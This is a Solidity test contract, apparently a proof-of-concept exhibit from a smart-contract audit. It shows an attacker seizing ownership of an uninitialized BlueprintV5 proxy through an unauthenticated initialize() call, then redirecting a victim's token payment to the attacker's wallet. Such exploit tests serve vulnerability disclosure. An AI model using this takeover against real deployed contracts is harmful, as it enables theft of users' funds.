// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

contract Exploit_9009_L07_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE1);
    address internal victim = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        // Simulate a freshly deployed, not-yet-initialized BlueprintV5 proxy.
        BlueprintV5 fresh = new BlueprintV5();

        _attacker(attacker);
        _victim(victim);
        _protocol(address(fresh));

        // Attacker seizes ownership through the unauthenticated initialize().
        bool ok = _bypass("publicInitialize", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize bypass failed");

        address owner = fresh.owner();
        assertTrue(owner != address(this), "ownership not seized");
        if (owner != attacker) {
            _attacker(owner);
        }

        _configure(fresh, owner);
        _victimPays(fresh);

        assertEq(mockToken.balanceOf(attacker), 100e18, "fee not redirected to attacker");
    }

    function _configure(BlueprintV5 fresh, address owner) internal {
        vm.startPrank(owner);
        fresh.setFeeCollectionWalletAddress(attacker);
        fresh.addPaymentAddress(address(mockToken));
        fresh.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.stopPrank();
    }

    function _victimPays(BlueprintV5 fresh) internal {
        mockToken.mint(victim, 100e18);
        vm.startPrank(victim);
        mockToken.approve(address(fresh), 100e18);
        fresh.createAgentWithToken(
            bytes32(uint256(1)),
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
        vm.stopPrank();
    }
}
